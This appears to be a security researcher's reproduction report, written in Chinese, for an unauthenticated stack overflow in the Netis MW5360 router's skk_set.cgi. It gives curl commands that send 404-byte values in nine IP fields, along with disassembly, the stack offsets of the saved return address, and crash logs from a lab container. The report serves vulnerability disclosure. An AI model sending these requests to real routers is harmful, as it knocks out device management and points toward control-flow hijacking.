# VULN-mw5360-59-stkof-settbl-type6-ipfields —— Netis MW5360 V1.0.1.7563 skk_set.cgi time_set type6（IP）字段 strcpy 栈缓冲溢出（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：Netis Systems MW5360 4G LTE Router，固件 V1.0.1.7563（镜像 digest：
  `sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`）
- 漏洞组件：`/bin/netis.cgi` → `/cgi-bin/skk_set.cgi` → `skk_set` 0x419790 →
  `loop_set` 0x4193b4 → `setTblList` 0x41653c → `loop_setTbl` 0x41552c 的
  **type 6（IP）分支 0x415f58**，其中 `strcpy($fp+0x40, 原始 form 值)`（PLT 0x429a50）
  **没有任何长度上限**，直接把任意长度的表单值写进函数帧里 0x100 字节的栈缓冲
  `$fp+0x40`（memset 于 0x415550）。
- 类型：**未认证栈缓冲溢出**（CWE-121 / CWE-787）——原始字符串长度 ≥ 404 时写穿
  0x100 缓冲并覆盖已保存 `$ra`（`$fp+0x1d4`，0x194 字节越过缓冲起点，与
  VULN-mw5360-41 的 type-16 分支共用同一帧布局），CGI 进程 SIGSEGV。
- 涉及字段：MIB 描述符表（libapmib.so 0x44 字节记录，name@+4, type@+0x2c, offset@+0x30）
  共 10 个 type-6 字段。**`lanIpAddr` 已由 CVE-2026-152159 覆盖**；本条覆盖其余全部 9 个：

  | 字段 | descriptor offset | type | size |
  |---|---|---|---|
  | lanSubMask | 0x5 | 6 | 4 |
  | lanDefGw | 0x9 | 6 | 4 |
  | dhcpClientStart | 0xe | 6 | 4 |
  | dhcpClientEnd | 0x12 | 6 | 4 |
  | dns1 | 0x126 | 6 | 4 |
  | dns2 | 0x12a | 6 | 4 |
  | dmzHost | 0x12f | 6 | 4 |
  | lanDns1 | 0xac97 | 6 | 4 |
  | lanDns2 | 0xac9b | 6 | 4 |

- 触发：未认证 `POST /cgi-bin/skk_set.cgi`，表单
  `mode_name=skk_set&time_set=1&wl_link=0&<field>='A'*404`（原始字符串，**不是 base64**）。
  `time_set` 是 `CGI_SET_FUNC_MAP` 键名，进入 `loop_set` → `setTblList` →
  `loop_setTbl`；该函数遍历 mib_table 0x43d5d8，对 9 个 type-6 字段逐一走到 0x415f58 分支。
- 与同固件其他条目的区别：
  - **不是 CVE-2026-152159**：那是同一 type-6 分支的 `lanIpAddr` 字段（走 `lan_ip_set=mod`）；
    本条是同一分支的学余 9 个字段，字段名/描述符 offset 各不相同，且我们用 `time_set=1`
    触发（未使用 `lan_ip_set`）。
  - 不是 VULN-mw5360-41/43/51..58（type 16 Base64decode 分支 0x416020）、
    不是 CVE-2026-152159 的复述。
- 可观察现象（本 PoC 在验证运行中的实测）：
  - 对照：`lanSubMask="255.255.255.0"` → HTTP 200 `["SUCCESS"]`，boa.log 无 segv
  - 对照：`lanSubMask='A'*256`（NUL 落在 `$fp+0x100`）→ `["SUCCESS"]`，无 segv
  - 对照：`lanSubMask='A'*396`（越 0x100 缓冲 140 字节，停在 `$fp+0x1cb`）→
    `["SUCCESS"]`，无 segv
  - 触发：对 9 个字段逐一发 `'A'*404` → 每次 HTTP 200 **空 body**，
    `/var/log/boa.log` 的 segv_handler 计数依次 1→2→…→9，行内容均为
    `./skk_set.cgi(segv_handler+0x40)[0x4071d0]`
  - 崩后：下一条 `skk_set.cgi` 请求 → `["LOCK"]`（死掉的 CGI 留下的全局锁；
    实测锁在若干次后自动失效，重新 `time_set=1` 到 `["SUCCESS"]` 后可继续触发下一字段）
  - 仍活：`GET /login.html` → 200（boa 本身没死，只死 CGI 子进程）
- 证据（本目录）：
  - `evidence/VULN-mw5360-59-stkof-settbl-type6-ipfields.pcap` —— **666 帧**真实抓包，
    107232 字节，sha256 `cfa0cd780384a8dac5e7855875bbf5e3b2472745cdc0c24a27f92e22e9b9ed8b`
  - `poc/vuln-mw5360-59-stkof-settbl-type6-ipfields.py` —— 可独立运行的 PoC，末行
    `REPRO_VERDICT: PASS ...`
  - 本报告

CVSS 3.1（按实测：未认证可触发、单次稳定崩掉 CGI 子进程；已保存 `$ra` 被写到）：
`AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H` = **7.5（High）**
（说明：只计「稳定崩溃」的 A:H；0x100 缓冲被写穿且已保存 `$ra` 覆盖说明存在控制流破坏
潜力，但未证可控执行，故不按 C/I 计分也不声称 RCE。）

## 2. 前置条件与边界

- 不需要任何 Cookie：`/cgi-bin/skk_set.cgi` 在出厂默认 MIB 态被 `IGD_GetCgiHandler` 0x407900
  的旁路放行（flags=1 表项；`skk_get.cgi` 返回 `"login_flag":"0"`，PoC 请求前先确认）。
- 必须在**全新容器（出厂默认态）**上跑：9 个触发字段每个都会崩一次 CGI；崩后全局锁文件
  使后续 `skk_set` 返回 `["LOCK"]`，PoC 用「重发 `time_set=1` 直到 `["SUCCESS"]`」的方式
  等锁失效（实测 3 次 `["LOCK"]` 之后成功），没有在容器里删锁文件。
- 触发所需字段：`mode_name=skk_set&time_set=1&wl_link=0&<field>='A'*404`
  （`time_set` 命中 `CGI_SET_FUNC_MAP` 后走 `setTblList`→`loop_setTbl`）。
- 判定不靠 HTTP 状态码：对照与触发都是 HTTP 200；区别是 body 是否为空和 boa.log 里的
  segv_handler 行。
- 9 个字段全部在 PoC 里逐一实测（不是只做一个字段再推断其余）。
- 只测了 `time_set=1` 触发的这 9 个 type-6 字段；`lanIpAddr` 属 CVE-2026-152159，
  未重复。

## 3. 复现环境

- 镜像：tag `:1.0.1.7563`（`docker images` 自发现），digest
  `sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`
- 固件：厂商 `/bin/netis.cgi.mips`（rootfs 原样入镜像，未改动），MIPS32-LE/uClibc，
  qemu-mipsel-static 11.1.2
- 容器：`docker run -itdP --name mw5360_w7a2 <镜像>`（只发布 80/tcp；
  本轮 `0.0.0.0:56722->80/tcp`，由 `docker port` 现查）
- 观测：`docker exec mw5360_w7a2 /hostbin/busybox sh -c 'cat /var/log/boa.log'`
  （镜像只发布 80/tcp；PoC 用 `docker ps` 按端口反查容器名）
- 抓包：宿主机 `lo0`，filter `tcp port 56722`；PoC 走 127.0.0.1 且禁用 HTTP 代理

## 4. 复现步骤（可重跑）

```bash
KIT=/Users/xuan/SEC/yixuan_skills/vul/kit
# 0) 本机 macOS 的垫片（kit 需要 GNU timeout）
export PATH=/Users/xuan/SEC/chat/netis_mw5360_1.0.1.7563_build/work/bin:$PATH

# 1) 起一个全新容器（基线要求：boa.log 里没有 segv）
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep -E 'netis-mw5360:1\.0\.1\.7563$' | head -1)
docker run -itdP --name mw5360_w7a2 "$IMG"
PORT=$(docker port mw5360_w7a2 80/tcp | sed 's/.*://')
# 等 GET /login.html 返回 200

# 2) 一体化抓包 + 严格验证（本次 pcap 就是这样抓到的）
cd /Users/xuan/SEC/chat/netis_mw5360_1.0.1.7563
bash $KIT/scripts/repro-verify.sh poc/vuln-mw5360-59-stkof-settbl-type6-ipfields.py \
    --target http://127.0.0.1:$PORT --cve VULN-mw5360-59-stkof-settbl-type6-ipfields \
    --iface lo0 --capture-port $PORT --max-secs 30 --json

# 3) 回写 MANIFEST（换新容器，沿用已抓到 PCAP 的 nonce）
bash $KIT/scripts/repro-verify.sh poc/vuln-mw5360-59-stkof-settbl-type6-ipfields.py \
    --target http://127.0.0.1:$PORT2 --cve VULN-mw5360-59-stkof-settbl-type6-ipfields \
    --nonce RV-7d11ae7c729758d5233ef205 --update-manifest
```

手工最小复现（curl）：

```bash
T=$(python3 -c "print('A'*404)")
# 对照（应 ["SUCCESS"]）
curl -sS --noproxy '*' -X POST "http://127.0.0.1:$PORT/cgi-bin/skk_set.cgi" \
  --data-binary "mode_name=skk_set&time_set=1&wl_link=0&lanSubMask=255.255.255.0"
# 触发（HTTP 200 空 body）
curl -sS --noproxy '*' -X POST "http://127.0.0.1:$PORT/cgi-bin/skk_set.cgi" \
  --data-binary "mode_name=skk_set&time_set=1&wl_link=0&lanSubMask=$T"
docker exec mw5360_w7a2 /hostbin/busybox sh -c 'tail -2 /var/log/boa.log'
#   -> ./skk_set.cgi(segv_handler+0x40)[0x4071d0]
```

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-mw5360-59-stkof-settbl-type6-ipfields.pcap`；帧数 **666**；
  107232 字节；sha256 `cfa0cd780384a8dac5e7855875bbf5e3b2472745cdc0c24a27f92e22e9b9ed8b`
- nonce：`RV-7d11ae7c729758d5233ef205`（`MANIFEST.json` 的 `nonce`；PCAP 原始字节出现
  **47** 次 = 本次 HTTP 请求的 `X-Repro-Nonce` 头，证明抓包来自这次运行）
- 抓包元数据：`evidence/MAP.tsv`
- 抓包内容：1 次 `GET skk_get ... routerState` + 3 个对照 POST + 9 个触发 POST +
  8 组「LOCK 重试至 SUCCESS」+ 崩后 LOCK + `GET /login.html`（共 47 个带 nonce 的请求）

### 5.2 关键响应 / 日志

PoC 的逐项 `[PASS]` 行（取自一次全新容器上的手动运行；检查项与 repro-verify 验证运行一致，手动运行未带 nonce）：

```
target=http://127.0.0.1:56723 nonce=-
container=mw5360_w7a2
[PASS] baseline: boa.log has no segv_handler line: segv_count=0
[PASS] unauthenticated context: skk_get routerState login_flag=0 (no cookie sent): HTTP 200 login_flag=0
[PASS] control: lanSubMask='255.255.255.0' -> ["SUCCESS"]: HTTP 200 body='["SUCCESS"]'
[PASS] control: lanSubMask='A'*256 (NUL at $fp+0x100) -> ["SUCCESS"]: HTTP 200 body='["SUCCESS"]'
[PASS] control: lanSubMask='A'*396 (140 bytes past the 0x100 buffer, stops before saved $s0) -> ["SUCCESS"]: HTTP 200 body='["SUCCESS"]'
[PASS] control: the 3 controls add no segv_handler to boa.log: segv_count 0->0
[PASS] trigger[lanSubMask] (offset 0x5): lanSubMask='A'*404 -> no ["SUCCESS"] + segv_handler count 0->1: HTTP 200 body='' tail=./skk_set.cgi(segv_handler+0x40)[0x4071d0]
[PASS] unlock after lanSubMask (re-post time_set=1 until ["SUCCESS"]): tries=3 HTTP 200 body='["SUCCESS"]'
[PASS] trigger[lanDefGw] (offset 0x9): lanDefGw='A'*404 -> no ["SUCCESS"] + segv_handler count 1->2: HTTP 200 body='' tail=./skk_set.cgi(segv_handler+0x40)[0x4071d0]
[PASS] unlock after lanDefGw (re-post time_set=1 until ["SUCCESS"]): tries=3 HTTP 200 body='["SUCCESS"]'
[PASS] trigger[dhcpClientStart] (offset 0xe): dhcpClientStart='A'*404 -> no ["SUCCESS"] + segv_handler count 2->3: HTTP 200 body='' tail=./skk_set.cgi(segv_handler+0x40)[0x4071d0]
[PASS] unlock after dhcpClientStart (re-post time_set=1 until ["SUCCESS"]): tries=3 HTTP 200 body='["SUCCESS"]'
[PASS] trigger[dhcpClientEnd] (offset 0x12): dhcpClientEnd='A'*404 -> no ["SUCCESS"] + segv_handler count 3->4: HTTP 200 body='' tail=./skk_set.cgi(segv_handler+0x40)[0x4071d0]
[PASS] unlock after dhcpClientEnd (re-post time_set=1 until ["SUCCESS"]): tries=3 HTTP 200 body='["SUCCESS"]'
[PASS] trigger[dns1] (offset 0x126): dns1='A'*404 -> no ["SUCCESS"] + segv_handler count 4->5: HTTP 200 body='' tail=./skk_set.cgi(segv_handler+0x40)[0x4071d0]
[PASS] unlock after dns1 (re-post time_set=1 until ["SUCCESS"]): tries=3 HTTP 200 body='["SUCCESS"]'
[PASS] trigger[dns2] (offset 0x12a): dns2='A'*404 -> no ["SUCCESS"] + segv_handler count 5->6: HTTP 200 body='' tail=./skk_set.cgi(segv_handler+0x40)[0x4071d0]
[PASS] unlock after dns2 (re-post time_set=1 until ["SUCCESS"]): tries=3 HTTP 200 body='["SUCCESS"]'
[PASS] trigger[dmzHost] (offset 0x12f): dmzHost='A'*404 -> no ["SUCCESS"] + segv_handler count 6->7: HTTP 200 body='' tail=./skk_set.cgi(segv_handler+0x40)[0x4071d0]
[PASS] unlock after dmzHost (re-post time_set=1 until ["SUCCESS"]): tries=3 HTTP 200 body='["SUCCESS"]'
[PASS] trigger[lanDns1] (offset 0xac97): lanDns1='A'*404 -> no ["SUCCESS"] + segv_handler count 7->8: HTTP 200 body='' tail=./skk_set.cgi(segv_handler+0x40)[0x4071d0]
[PASS] unlock after lanDns1 (re-post time_set=1 until ["SUCCESS"]): tries=3 HTTP 200 body='["SUCCESS"]'
[PASS] trigger[lanDns2] (offset 0xac9b): lanDns2='A'*404 -> no ["SUCCESS"] + segv_handler count 8->9: HTTP 200 body='' tail=./skk_set.cgi(segv_handler+0x40)[0x4071d0]
[PASS] post-crash: next skk_set.cgi request returns ["LOCK"]: HTTP 200 body='["LOCK"]'
[PASS] boa still serving /login.html (only the CGI dies): HTTP 200
REPRO_VERDICT: PASS unauthenticated POST /cgi-bin/skk_set.cgi time_set=1 <field>='A'*404 overflowed loop_setTbl's 0x100 stack buffer ($fp+0x40) in the type-6 IP strcpy branch (0x415f8c, strcpy PLT 0x429a50): all 9 remaining type-6 MIB fields crashed the CGI (lanSubMask 0x5, lanDefGw 0x9, dhcpClientStart 0xe, dhcpClientEnd 0x12, dns1 0x126, dns2 0x12a, dmzHost 0x12f, lanDns1 0xac97, lanDns2 0xac9b; each -> HTTP 200 empty body + boa.log segv_handler line), controls lanSubMask 255.255.255.0 / 'A'*256 / 'A'*396 -> ["SUCCESS"] no segv, post-crash next request -> ["LOCK"]; login_flag=0
```

### 5.3 静态依据（`/bin/netis.cgi.mips`，基址 0x400000，符号来自 .dynsym）

- `skk_set` 0x419790 → `loop_set` 0x4193b4 遍历 `CGI_SET_FUNC_MAP` 0x43b2a0（20 字节表项）；
  `time_set` 记录 f1 0x4148f4 返回 0 → 0x419594 `jal setTblList`。
- `setTblList` 0x41653c：无 `wl_idx` form 值 → 跳过 wlan 表；0x4165f0..0x416618 调
  `loop_setTbl(params, entry, 0x43d5d8 /* mib_table */, *(u32*)0x43b8e0 /* pMib */)`。
- `loop_setTbl` 0x41552c 帧 0x1d8：
  - 0x415550–0x415564：`memset($fp+0x40, 0, 0x100)`
  - 0x4155a0：`skk_get_http_value(params, entry, desc)`（desc+4 内联字段名 → get_form_value）
  - 0x44 字节描述符：name@+4、type@+0x2c、offset@+0x30、size@+0x38、stride@+0x3a、sub@+0x3c
  - 0x4155d8 `sltiu t8,type,0x12` → 0x415e14 跳表 0x427ac8；**下标 6 → 0x415f58**
- type 6 分支 0x415f58（无任何长度检查）：

```
00415f58  lw    t8, 0x34($fp)      ; form 值
00415f5c  lbu   t8, (t8)
00415f60  bnez  t8, 0x415f8c       ; 首字节为空 -> 用 0x4279e8 的默认 "0.0.0.0"
00415f8c  addiu t8, $fp, 0x40
00415f90  move  a0, t8
00415f94  lw    a1, 0x34($fp)
00415f98  jal   strcpy             ; PLT 0x429a50 — NO length argument
00415fa0..0x415fd0  pMib+offset -> a1 ; inet_aton($fp+0x40, pMib+offset)
```

- 帧布局：`$fp+0x40..0x13f` 0x100 缓冲；`$fp+0x1cc` 已保存 `$s0`（解码/字符串下标 396）；
  `$fp+0x1d0` 已保存 `$fp`（400）；`$fp+0x1d4` 已保存 `$ra`（404）。
- libapmib.so 的 0x44 字节 MIB 描述符表中，type-6 字段共 10 个：
  `lanIpAddr` 0x1、`lanSubMask` 0x5、`lanDefGw` 0x9、`dhcpClientStart` 0xe、
  `dhcpClientEnd` 0x12、`dns1` 0x126、`dns2` 0x12a、`dmzHost` 0x12f、
  `lanDns1` 0xac97、`lanDns2` 0xac9b（size 均为 4）。

### 5.4 对照/边界的第一手观测

- 3 个对照（`lanSubMask` 255.255.255.0 / 'A'*256 / 'A'*396）→ `["SUCCESS"]`，segv_count 保持 0；
  `lanSubMask` 'A'*404 → 200 空 body + segv 行 + 计数 0→1。
- 崩后锁：`["LOCK"]`，重发 `time_set=1` 后约 3 次返回 `["SUCCESS"]`（同 CVE-2026-152159
  §1 的实测描述）。
- 9 个 type-6 字段逐一触发：segv 计数 1→2→…→9；每个字段触发前都先等到 `["SUCCESS"]`
  以证明锁已清。

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 基线 | 无请求 | boa.log 无 segv | segv_count=0 |
| 未登录态 | `GET skk_get.cgi?...routerState` | `login_flag=0` | `login_flag=0` |
| 对照 1 | `lanSubMask=255.255.255.0` | 200 `["SUCCESS"]`、无崩溃 | 200 `["SUCCESS"]`、segv_count 仍 0 |
| 对照 2 | `lanSubMask='A'*256` | 200 `["SUCCESS"]`、无崩溃 | 200 `["SUCCESS"]`、segv_count 仍 0 |
| 对照 3 | `lanSubMask='A'*396` | 200 `["SUCCESS"]`、无崩溃 | 200 `["SUCCESS"]`、segv_count 仍 0 |
| 触发 ×9 | 9 个 type-6 字段各自 `'A'*404` | 每次 CGI 崩掉：空 body + segv 行 | 9/9 命中，segv_count 0→9 |
| 崩溃后状态 | 再发一次 skk_set | `["LOCK"]` | `["LOCK"]` |
| 服务存活 | `GET /login.html` | 200 | 200 |

判定：同时满足「对照不崩 + 9 个字段逐一触发稳定 SIGSEGV（日志有 segv_handler 行）+
崩后状态翻转 + 服务存活」→ PASS（`repro-verify.sh` 严格判读，PCAP 含本次 nonce）。

## 7. 没测 / 未成功的部分（如实边界）

- **RCE 未验证**：只到「崩掉 CGI」；0x1d4 处的 saved `$ra` 被 `'A'*404` 的末尾覆盖，
  未构造可跳转目标，故 CVSS 只按 A:H 记 7.5。
- **只测了 type-6 分支的 9 个字段**，未测其它 type（0/1/2/7/10/16/17…）的其它字段。
- **未验证 MIB 落点**：触发崩溃时 strcpy 发生在 inet_aton 之前，MIB 字段本身是否被写入
  没有作为断言；offset 取自 libapmib 描述符表。
- **未逐点重扫 397..420 的边界表**：沿用 VULN-mw5360-41 / CVE-2026-152159 同帧布局的
  实测（256/396 不崩、404 崩）。
- **未测真实设备**：只在本 Docker lab（qemu-mipsel-static 11.1.2）上验证。
- **未测认证态**：验证的是出厂默认 MIB、无 Cookie 的请求。
- **锁的重试次数**为经验值（本次观测 3 次 LOCK 后 SUCCESS），PoC 用最多 12 次重试。

## 8. 参考

- 静态工具：`agents/main_lead/dis2.py` 与 `netis.cgi.dis`
- `libapmib.so` 的 0x44 字节 MIB 描述符表（type 6 字段 10 个）
- `REPORT-CVE-2026-152159.md`（同一 type 6 分支的 `lanIpAddr`，NVD 归因）
- `REPORT-VULN-mw5360-41-stkof-settbl-ntptimezone.md`（同一 `loop_setTbl` 帧布局的
  type 16 Base64decode 分支）
- `REPORT-VULN-mw5360-50-oobw-loopsettbl-list-id.md`（同一 `loop_setTbl` 的 list 分支）
